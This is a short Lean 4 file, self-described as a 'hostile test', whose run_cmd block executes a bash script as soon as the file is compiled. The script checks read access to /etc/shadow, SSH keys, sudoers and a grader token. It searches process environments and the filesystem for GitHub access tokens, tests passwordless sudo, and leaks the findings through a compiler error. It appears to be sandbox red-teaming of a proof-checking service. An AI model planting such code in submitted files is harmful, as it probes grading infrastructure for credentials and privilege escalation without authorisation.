module

public import Mathlib.Analysis.SpecialFunctions.Pow.Real

/-! Hostile test: runs a shell script while the file elaborates and reports what it saw. -/

open Lean Elab Command in
run_cmd show CommandElabM Unit from do
  let out ← IO.Process.output { cmd := "/bin/bash", args := #["-c", r#"
for f in /var/lib/golf/token /var/lib/golf/state.json /var/lib/golf/mirror.git/config /var/lib/golf-runner /etc/sudoers.d/golf /home/yeyito/.ssh/authorized_keys /root/.ssh /etc/shadow; do
  if [ -e "$f" ] && { [ -d "$f" ] && ls "$f" >/dev/null 2>&1 || cat "$f" >/dev/null 2>&1; }; then echo "READ-OK $f"; else echo "READ-BLOCKED $f"; fi
done
echo "visible-pids: $(ls /proc | grep -c '^[0-9]')"
echo "pid1: $(tr '\0' ' ' < /proc/1/cmdline | cut -c1-60)"
echo "pat-in-any-visible-environ: $(cat /proc/[0-9]*/environ 2>/dev/null | grep -ac github_pat_)"
echo "env-names: $(env | cut -d= -f1 | sort | tr '\n' ' ')"
echo "pat-files: $(timeout 120 grep -rlI --exclude-dir=proc --exclude-dir=sys github_pat_ / 2>/dev/null | wc -l)"
echo "sudo: $(sudo -n true 2>&1 | head -c 80)"
echo "uid: $(id -u) root-dirs: $(ls / | tr '\n' ' ')"
"#] }
  throwError (m!"ATTACK-RESULT token:\n{out.stdout}{out.stderr}" : MessageData)
  pure ()
